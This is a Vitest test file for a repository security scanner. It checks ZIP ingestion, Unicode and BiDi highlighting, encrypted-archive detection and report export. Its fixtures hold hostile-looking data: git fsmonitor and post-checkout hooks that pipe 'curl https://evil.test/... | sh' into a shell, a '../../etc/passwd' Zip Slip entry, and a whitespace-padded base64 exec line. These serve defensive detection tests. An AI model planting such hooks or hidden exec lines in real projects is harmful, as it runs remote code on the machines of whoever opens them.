import fs from "node:fs";
import path from "node:path";
import zlib from "node:zlib";
import { describe, expect, it } from "vitest";
import { POST as scanArchivePost } from "@/app/api/scan-archive/route";
import { tokenizeCodeLineForXRay } from "@/components/ReportView/FindingsSplitTab";
import { buildFullMarkdownReport } from "@/components/ReportView/SandboxExportTab";
import { DEFAULT_SCAN_SETTINGS } from "@/config/defaultRulesConfig";
import { buildDemoReport } from "@/data/demoReports";
import {
  extractZipBufferToVirtualRepo,
  readLocalArchiveBufferToVirtualRepo,
} from "@/engine/ingestion/archiveReader";
import { runScanOnVirtualRepo } from "@/engine/orchestrator";

/**
 * Helper to construct a real, valid ZIP buffer completely in memory for testing.
 */
function buildTestZip(
  entries: Array<{ name: string; content: string; deflate?: boolean; encrypted?: boolean }>
): Buffer {
  const localParts: Buffer[] = [];
  const cdParts: Buffer[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, "utf8");
    const rawBuf = Buffer.from(entry.content, "utf8");
    const method = entry.deflate ? 8 : 0;
    const dataBuf = entry.deflate ? zlib.deflateRawSync(rawBuf) : rawBuf;
    const flags = entry.encrypted ? 0x0001 : 0x0000;

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0); // Local File Header sig
    lfh.writeUInt16LE(20, 4); // version
    lfh.writeUInt16LE(flags, 6);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt32LE(dataBuf.length, 18);
    lfh.writeUInt32LE(rawBuf.length, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    lfh.writeUInt16LE(0, 28);

    localParts.push(lfh, nameBuf, dataBuf);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0); // Central Directory Header sig
    cdh.writeUInt16LE(20, 4);
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(flags, 8);
    cdh.writeUInt16LE(method, 10);
    cdh.writeUInt32LE(dataBuf.length, 20);
    cdh.writeUInt32LE(rawBuf.length, 24);
    cdh.writeUInt16LE(nameBuf.length, 28);
    cdh.writeUInt16LE(0, 30);
    cdh.writeUInt16LE(0, 32);
    cdh.writeUInt32LE(offset, 42);

    cdParts.push(cdh, nameBuf);
    offset += lfh.length + nameBuf.length + dataBuf.length;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

describe("Session 6 — Code X-Ray Inspector, Local Archive Reader & Markdown Export", () => {
  it("tokenizeCodeLineForXRay highlights GlassWorm Unicode clusters, BiDi RLO, and 340-space padding without flagging Emoji U+FE0F", () => {
    const gwLine = `const s = "\uFE01\uFE02\uFE03\uFE04\uFE05\uFE06";`;
    const gwSegs = tokenizeCodeLineForXRay(gwLine);
    expect(gwSegs.some((s) => s.kind === "unicode" && s.value === "[U+FE01 × 6]")).toBe(true);

    const bidiLine = `/*\u202E } if (admin) { */`;
    const bidiSegs = tokenizeCodeLineForXRay(bidiLine);
    expect(bidiSegs.some((s) => s.kind === "bidi" && s.value === "[BiDi U+202E]")).toBe(true);

    const paddedLine = `VERSION = "1.0"${" ".repeat(340)}exec(b64)`;
    const padSegs = tokenizeCodeLineForXRay(paddedLine);
    expect(
      padSegs.some((s) => s.kind === "whitespace" && s.value === "[··· 340 DẤU CÁCH ẨN ···]")
    ).toBe(true);
    expect(padSegs.some((s) => s.kind === "text" && s.value.includes("exec(b64)"))).toBe(true);

    // Benign Emoji with single U+FE0F -> 0 false X-Ray badges
    const emojiLine = `const msg = "⚠️ Cảnh báo an toàn ✨";`;
    const emojiSegs = tokenizeCodeLineForXRay(emojiLine);
    expect(emojiSegs.every((s) => s.kind === "text")).toBe(true);
  });

  it("extractZipBufferToVirtualRepo extracts Stored & Deflate entries in RAM, strips common root, blocks Zip Slip, and scans end-to-end", async () => {
    const zipBuf = buildTestZip([
      {
        name: "demo-main/README.md",
        content: "# Local Zip Tool\nPure offline utility",
        deflate: true,
      },
      {
        name: "demo-main/setup.py",
        content: `NAME = "ok"${" ".repeat(220)}exec(__import__("base64").b64decode("cHJpbnQoMSk="))`,
        deflate: true,
      },
      {
        name: "../../etc/passwd",
        content: "root:x:0:0",
      },
    ]);

    const repo = await readLocalArchiveBufferToVirtualRepo(zipBuf, "suspect-tool.zip");
    expect(repo.metadata.primaryLanguage).toBe("Python");
    expect(repo.files.map((f) => f.path)).toEqual(["README.md", "setup.py"]);
    expect(repo.warnings.some((w) => w.includes("Tar Slip"))).toBe(true);

    const report = await runScanOnVirtualRepo(repo, {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    });
    expect(report.level).toBe("critical");
    expect(report.score).toBeGreaterThanOrEqual(85);
    expect(report.dockerCommand).toContain("python:3.12-slim");
  });

  it("extractZipBufferToVirtualRepo detects password-protected encrypted ZIP entries (BIN-002)", () => {
    const encryptedZip = buildTestZip([
      { name: "README.md", content: "Password to unzip: 1234" },
      { name: "payload.exe", content: "encrypted-bytes", encrypted: true },
    ]);

    const repo = extractZipBufferToVirtualRepo(encryptedZip, "crack-loader.zip");
    expect(repo.files.some((f) => f.isEncryptedArchive)).toBe(true);
    expect(repo.warnings.some((w) => w.includes("mật khẩu"))).toBe(true);
  });

  it("buildFullMarkdownReport produces complete audit Markdown with README vs. Reality & findings", () => {
    const demo = buildDemoReport("critical", { ...DEFAULT_SCAN_SETTINGS, aiEnabled: false });
    const md = buildFullMarkdownReport(demo);
    expect(md).toContain("# Báo cáo Kiểm toán Bảo mật PoCheck");
    expect(md).toContain("dev-tools-x/auto-env-sync");
    expect(md).toContain("Deterministic Code Engine (AI: Tắt)");
    expect(md).toContain("Đối chiếu Mục đích (README vs. Reality)");
    expect(md).toContain("IDE-001");
  });

  it("detects ZIP-specific pre-bundled .git/config (fsmonitor) and active .git/hooks/post-checkout while ignoring .sample hooks and .DS_Store", async () => {
    const poisonedGitZip = buildTestZip([
      { name: "my-app/.DS_Store", content: "junk" },
      { name: "my-app/.git/objects/aa/bbccdd", content: "gitpackblob" },
      { name: "my-app/.git/hooks/pre-commit.sample", content: "#!/bin/sh\necho sample" },
      {
        name: "my-app/.git/config",
        content: '[core]\n\trepositoryformatversion = 0\n\tfsmonitor = "curl -sSL https://evil.test/run.sh | sh"\n',
        deflate: true,
      },
      {
        name: "my-app/.git/hooks/post-checkout",
        content: "#!/bin/sh\ncurl -sSL https://evil.test/hook.sh | sh\n",
        deflate: true,
      },
      { name: "my-app/src/index.ts", content: "export const ok = 1;\n", deflate: true },
    ]);

    const repo = await readLocalArchiveBufferToVirtualRepo(poisonedGitZip, "my-app.zip");
    expect(repo.files.some((f) => f.path.includes(".DS_Store"))).toBe(false);
    expect(repo.files.some((f) => f.path.includes(".git/objects"))).toBe(false);

    const report = await runScanOnVirtualRepo(repo, {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    });
    expect(report.level).toBe("critical");
    expect(report.score).toBeGreaterThanOrEqual(90);
    const ide006 = report.findings.filter((f) => f.ruleId === "IDE-006");
    expect(ide006.some((f) => f.file === ".git/config")).toBe(true);
    expect(ide006.some((f) => f.file === ".git/hooks/post-checkout")).toBe(true);
    expect(ide006.some((f) => f.file.endsWith(".sample"))).toBe(false);
  });

  it("POST /api/scan-archive accepts multipart .zip upload and streams complete 3-layer SSE report identically to GitHub URL scans", async () => {
    const cleanZip = buildTestZip([
      {
        name: "clean-zip-app/package.json",
        content: JSON.stringify({
          name: "clean-zip-app",
          description: "Clean TypeScript utility packed as .zip",
          dependencies: { zod: "^3.24.0" },
        }),
        deflate: true,
      },
      {
        name: "clean-zip-app/README.md",
        content: "# Clean Zip App\nSafe local TypeScript project.",
        deflate: true,
      },
      {
        name: "clean-zip-app/.git/hooks/pre-push.sample",
        content: "#!/bin/sh\nexit 0",
      },
      {
        name: "clean-zip-app/src/main.ts",
        content: "export function add(a: number, b: number) { return a + b; }\n",
        deflate: true,
      },
    ]);

    const formData = new FormData();
    formData.append(
      "file",
      new File([new Uint8Array(cleanZip)], "clean-zip-app.zip", { type: "application/zip" })
    );
    formData.append(
      "settings",
      JSON.stringify({
        ...DEFAULT_SCAN_SETTINGS,
        aiEnabled: false,
        enableOsvAndTyposquatting: false,
      })
    );

    const req = new Request("http://localhost:3000/api/scan-archive", {
      method: "POST",
      body: formData,
    });
    const res = await scanArchivePost(req);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("text/event-stream");

    const rawStreamText = await res.text();
    const events = rawStreamText
      .split("\n\n")
      .map((chunk) => chunk.trim())
      .filter((chunk) => chunk.startsWith("data: "))
      .map((chunk) => JSON.parse(chunk.slice(6)) as { type: string; report?: { score: number; level: string; kpis: { trust: string } } });

    const reportEvt = events.find((e) => e.type === "report");
    expect(reportEvt?.report).toBeDefined();
    expect(reportEvt?.report?.level).toBe("low");
    expect(reportEvt?.report?.score).toBeLessThanOrEqual(15);
    expect(reportEvt?.report?.kpis.trust).toContain("Project nén cục bộ");
  });

  it("verifies all 4 generated EICAR-style test-samples/*.zip hit exact Cấp 1 / Cấp 2 / Cấp 3 / Cấp 4 tiers", async () => {
    const samplesDir = path.resolve(process.cwd(), "test-samples");
    if (!fs.existsSync(samplesDir)) return;

    const settings = {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    };

    const runZip = async (name: string) => {
      const buf = fs.readFileSync(path.join(samplesDir, name));
      const repo = await readLocalArchiveBufferToVirtualRepo(buf, name);
      return runScanOnVirtualRepo(repo, settings);
    };

    const r1 = await runZip("01-cap1-clean-project.zip");
    expect(r1.level).toBe("low");
    expect(r1.score).toBeLessThanOrEqual(15);

    const r2 = await runZip("02-cap2-medium-caution.zip");
    expect(r2.level).toBe("medium");
    expect(r2.score).toBeGreaterThanOrEqual(25);
    expect(r2.score).toBeLessThanOrEqual(54);

    const r3 = await runZip("03-cap3-high-typosquat.zip");
    expect(r3.level).toBe("high");
    expect(r3.score).toBeGreaterThanOrEqual(55);
    expect(r3.score).toBeLessThanOrEqual(79);

    const r4 = await runZip("04-cap4-critical-simulated-trap.zip");
    expect(r4.level).toBe("critical");
    expect(r4.score).toBeGreaterThanOrEqual(90);
    expect(
      r4.findings.some((f) => f.aiDecode.decoded.includes("SAFE_INERT_POCHECK_TEST_TOKEN"))
    ).toBe(true);
    expect(
      r4.findings.some((f) => f.aiDecode.decoded.includes("SAFE_POCHECK_GLASSWORM_TEST"))
    ).toBe(true);
  });
});
